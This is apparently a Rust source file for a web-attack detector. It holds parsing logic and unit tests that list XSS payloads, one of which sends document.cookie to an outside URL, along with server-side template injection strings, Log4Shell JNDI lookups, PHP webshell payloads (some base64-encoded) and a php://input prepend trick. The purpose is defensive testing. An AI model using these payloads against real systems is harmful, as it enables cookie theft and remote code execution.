    let names_call = |inside: &[u8]| inside.split(|c| matches!(c, b'\'' | b'"')).skip(1).step_by(2).any(|name| PHP_CALLS.has(name));
    loop {
        let Some(&last) = piece.last() else { return false };
        match last {
            b')' | b']' | b'}' => {
                let first = b"([{"[usize::from(last == b']') + 2 * usize::from(last == b'}')];
                let mut depth = 0;
                let start = piece.iter().rposition(|c| {
                    depth += i32::from(*c == last) - i32::from(*c == first);
                    depth == 0
                });
                let Some(start) = start else { return false };
                let inside = &piece[start + 1..piece.len() - 1];
                piece = &piece[..start];
                // (function (a) { … })(window) is JavaScript, and what it calls in PHP is found by its name.
                let is_code = || !inside.trim_ascii_start().starts_with(b"function") && read(inside, Kind::Php, false, None).is_some();
                if last == b')' {
                    return has_words(inside) && !piece.last().is_some_and(|c| is_name(*c)) && is_code();
                }
                if names_call(inside) || last == b'}' && piece.ends_with(b"$") && is_code() {
                    return true;
                }
            }
            b'\'' | b'"' => return names_call(&piece[piece[..piece.len() - 1].iter().rposition(|c| *c == last).unwrap_or(0)..]),
            c if is_name(c) => {
                let (front, name) = piece.split_at(piece.iter().rposition(|c| !is_name(*c)).map_or(0, |n| n + 1));
                return is_variable(front, name);
            }
            _ => return false,
        }
    }
}

/// Whether `name` is a variable that PHP fills from the request, or that the text gives a value before.
fn is_variable(before: &[u8], name: &[u8]) -> bool {
    PHP_VARIABLES.has(name) || name.len() > 1 && name[0] == b'$' && !name[1].is_ascii_digit() && is_given(before, name)
}

/// `auto_prepend_file=php://input`
fn sets_php(s: &[u8]) -> bool {
    /// None of them has fewer letters.
    const SHORTEST: usize = 8;
    effort::tries(memchr::memchr_iter(b'=', s)).any(|at| {
        let front = s[..at].trim_ascii_end();
        let ends = |name: &&str| front.len() >= name.len() && front[front.len() - name.len()..].eq_ignore_ascii_case(name.as_bytes());
        let is_name =
            front.len() >= SHORTEST && front[front.len() - SHORTEST..].iter().all(|c| c.is_ascii_alphabetic() || matches!(c, b'_' | b'.'));
        is_name && PHP_SETTINGS.iter().any(ends)
    })
}

#[cfg(test)]
mod tests {
    use super::{Kind, holds_tag, in_php, in_template, is_script, is_uncalled, runs};

    fn wrong(is: impl Fn(&[u8]) -> bool, wanted: bool, texts: &[&'static str]) -> Vec<&'static str> {
        texts.iter().copied().filter(|text| is(text.as_bytes()) != wanted).collect()
    }

    /// Each tag once went over everything in front of it, and each comment over everything behind it, which took a minute here.
    #[test]
    fn many_tags_and_comments_are_read_once() {
        let start = std::time::Instant::now();
        assert!(!holds_tag(&b"<b".repeat(500_000)) && holds_tag(b"a('<b')") && !holds_tag(b"a<b('c')"));
        assert!(is_uncalled(&[b"function(){", &b"//\n".repeat(300_000)[..], b"}"].concat()));
        assert!(!is_uncalled("function(){//\u{2028}}b()//\n}".as_bytes()) && is_uncalled("function(){//}\n}".as_bytes()));
        assert!(start.elapsed().as_secs() < 10, "{:?}", start.elapsed());
    }

    #[test]
    fn brackets_may_be_as_deep_as_they_like() {
        let deep = |before: &str, inside: &str, after: &str| {
            [before.as_bytes(), &b"(".repeat(5000), inside.as_bytes(), &b")".repeat(5000), after.as_bytes()].concat()
        };
        assert!(in_template(&deep("{{", "7*7", "}}")) && in_php(&deep("system", "'id'", ";")) && runs(&deep("alert", "1", ""), Kind::Page));
        assert!(in_template(b"$\\A{3*3333}") && in_template(b"$\\\\A{3*3333}") && !in_template(b"C$\\a b{1}"));
        assert!(in_php(b"cats');echo 'a'.md5('b');//") && !in_php(b"(see 'a'); then b //"));
        assert!(in_php(b"echo md5(\"a\");") && !in_php(b"echo (a);") && !in_php(b"echo of the past (2);"));
        assert!(!in_template(&deep("{{", "price", "}}")) && !runs(&deep("a note ", "see below", ""), Kind::Page));
    }

    #[test]
    fn a_number_takes_no_new_value() {
        assert!(!runs(b"2888=resource,2889=fetch,2890=http", Kind::Page) && !runs(b"'a' = fetch", Kind::Page));
        assert!(!runs(b"a(3=4,9=fetch)", Kind::Page) && runs(b"a(b=4,c=fetch)", Kind::Page));
        assert!(runs(b"alert(1)=1", Kind::Page) && runs(b"1==fetch('a')", Kind::Page));
    }

    #[test]
    fn finds_code_in_a_page() {
        let page = |s: &[u8]| runs(s, Kind::Page);
        let attacks = [
            "alert(1)",
            "'-alert(1)-'",
            "';alert(1)//",
            "\";alert(document.cookie);\"",
            "alert`1`",
            "document.location='http://example.com/?'+document.cookie;alert(1)",
            "[].constructor.constructor('alert(1)')()",
            "eval(atob('YWxlcnQoMSk='))",
            "function(){alert(1)}()",
            "if(1){alert(1)}",
            "x=>{alert(x)}",
            "window['al'+'ert'](1)",
            "prompt?.(document?.cookie)",
            "document.vulnerable=true",
            "document . body.append(x)",
            "document/**/.title=1",
            "document.querySelector('a').click()",
            "document[x]()",
            "');alert(1);('",
            "\"])}catch(e){if(!this.x)alert(document.domain),this.x=1}//",
            "window . alert(1)",
            "window.\nalert(1)",
            "window ?. [ 'alert' ](1)",
            "(window)['alert'](1)",
            "[]['constructor']['constructor']('alert(1)')()",
            "a=window,b='alert',a[b](1)",
            "1\r-->x\ralert(1)",
            "//x\ralert(1)",
            "onload=alert",
            "class A{static x=alert(1)}",
            "class A extends alert(1){}",
            "({get x(){alert(1)}}).x",
            "({set x(a){alert(a)}}).x=1",
            "[...{*[Symbol.iterator](){yield alert(1)}}]",
            "[1].forEach(alert),{x(){alert(1)}}.x()",
        ];
        assert_eq!(wrong(page, true, &attacks), [""; 0]);
        let texts = [
            "",
            "event.context.window.location",
            "Is this the top (or open) window?",
            "a=1&b=2",
            "k*V(64PLZF{{0~f@/E7JCO;MQIr$%C@Qq{EI6FfknD-",
            "{\"a\":\"b(c)\"}",
            "document._l();",
            "document.hideMenu()",
            "Read the document. Cookies are listed below.",
            "Close the window . Open the door (1)",
            "a=list,b='name',a[b]",
            "onset=slow",
            "class A extends B{}",
            "{get name(){return 1}}",
        ];
        assert_eq!(wrong(page, false, &texts), [""; 0]);
    }

    #[test]
    fn knows_a_script_that_stands_alone() {
        for script in
            ["[1].forEach(alert)", "alert(1)", "alert`1`", "self['alert'](1)", "eval(name)", "alert(document.cookie)", "confirm(1)"]
        {
            assert!(is_script(script.as_bytes()), "{script}");
        }
        for text in
            ["alert (1)", "alert (see below)", "prompt(s)", "Prompt(s)", "alert", "the alert(s) of today", "print(1)", "set an alert"]
        {
            assert!(!is_script(text.as_bytes()), "{text}");
        }
        assert!(!is_script(format!("alert(1){}", ";".repeat(300)).as_bytes()));
    }

    #[test]
    fn finds_code_in_a_template() {
        let attacks = [
            "{{7*7}}",
            "${7*7}",
            "#{7*7}",
            "<%= 7*7 %>",
            "{{config}} {{config.items()}}",
            "{{self.__init__.__globals__}}",
            "{{''.__class__.__mro__[2].__subclasses__()}}",
            "${T(java.lang.Runtime).getRuntime().exec('id')}",
            "{{constructor.constructor(alert`1`)()}}",
            "{% for c in [].__class__.__base__.__subclasses__() %}",
            "{{'a'|upper}}",
            "{{constructor.constructor(''alert(1)'')()}}",
            "${@print(\"a\")}",
            "${env:NAME}",
            "${jndi:ldap://example.com/a}",
            "${${lower:j}ndi:${lower:l}dap://example.com/a}",
            "${${::-j}${::-n}${::-d}${::-i}:rmi://example.com/a}",
            "x${${env:A:-j}n${env:A:-d}i:dns://example.com}",
            "#set($x = 7*7)$x",
            "#foreach($i in [1..3])$i#end",
            "<#assign x=7*7>",
            "${.data_model}",
            "<#list .globals?keys as k>${k}</#list>",
            "{$smarty.version}",
            "{math equation=\"7*7\"}",
            "{=7*7}",
            "{$x=7*7}",
            "{7*7}",
            "{='id'|exec}",
            "@(7*7)",
            "@DateTime.Now",
            "@php echo 1; @endphp",
            "{{printf \"%s\" .}}",
            "{{.System \"id\"}}",
            "{{ . }}",
            "{% debug %}",
            "{% if 7*7==49 %}a{% endif %}",
            "{% set x = 7*7 %}",
            "{{:7*7}}",
            "{!! env('APP_KEY') !!}",
            "[=7*7]",
            "[% 7*7 %]",
            "{{ handler.settings }}",
            "{{ messages.storages.0.signer.key }}",
            "<cfset a = 1>",
            "<xsl:value-of select=\"system-property('xsl:vendor')\"/>",
        ];
        assert_eq!(wrong(in_template, true, &attacks), [""; 0]);
        let texts = [
            "",
            "https://example.com/a?id=${UIPID()}&b=${IDS_key}",
            "@{a*b} ~{c<d} %{e|f}",
            "${NAME}",
            "{{name}}",
            "{{ user.first_name }}",
            "${us_privacy}&b=${random}",
            "a[b]{c}",
            "r){Q``!<3-kLUU1^Lw FJJJ.1hODT7kkh*V(64PLZF{{0~f@/E7J}}CO",
            "{\"a\":{\"b\":1}}",
            "#set of {a}",
            "ann@example.com (7*7)",
            "room @(3)",
            "{{#items}}{{.}}{{/items}}",
            "{% if user %}a{% endif %}",
            "{{ printf }}",
            "@DateTime",
            "{$name}",
            "{a=b}",
            "[=a=]",
            "<#1 in the list>",
            "{% include \"a.html\" %}",
            "<cffoo>",
        ];
        assert_eq!(wrong(in_template, false, &texts), [""; 0]);
    }

    #[test]
    fn finds_php_in_base64() {
        for text in [
            "PD9waHAgZWNobyAxOw==",
            "data:image/png;base64,PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==",
            "R0lGODlhPD9waHAgMTs=",
            "YTw/cGhwIDE7",
            "YWI8P3BocCAxOw==",
        ] {
            assert!(super::hides_php(text.as_bytes()), "{text}");
        }
        assert!(!super::hides_php(
            b"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
        ));
    }

    #[test]
    fn finds_php() {
        let attacks = [
            "<?php phpinfo();",
            "<?=`id`?>",
            "<? system('id'); ?>",
            ";phpinfo()",
            "system('id')",
            "system(id)",
            "$_GET['a']($_GET['b'])",
            "$a='system';$a('id')",
            "('sys'.'tem')('id')",
            "\"system\"('id')",
            "-d+allow_url_include=1 -d auto_prepend_file=php://input",
            "x\";eval($_POST[1]);//",
            "['system'][0]('id')",
            "$_GET[a]($_GET[b])",
            "${'_GET'}['a']('id')",
            "${exec(print(`echo A`.`echo $((10+79))`);//A",
            "phpinfo(1)",
            "system(end(getallheaders()))",
            "call_user_func(system,'id')",
        ];
        assert_eq!(wrong(in_php, true, &attacks), [""; 0]);
        let texts = [
            "",
            "home theatre system (pos 9) | homebase",
            "the operating system (OS) which is known",
            "results = regex.exec(location.search);",
            "{title:$t('ItemsinCart')}",
            "a_/;a_?]0o7r6h)(:nx>v[$d(]3/}'ypjb!g:3>5/)h}ak@*%i55c",
            "wv<#7Ff =_uxmp0G$Lfx\"h,Lb<vN]|ln<? '9^,J:?rw^4l6E",
            "lang=en;user_agent=mozilla/5.0 (windows nt 10.0)",
            "a file (2 MB)",
            "Holiday - Copy - Copy (2).jpg",
            "id,items(deleted,id,file(kind,modifiedDate,owners(email)))",
            "z$[a](b]$_x[1](c)$(d)$=4",
        ];
        assert_eq!(wrong(in_php, false, &texts), [""; 0]);
    }
}
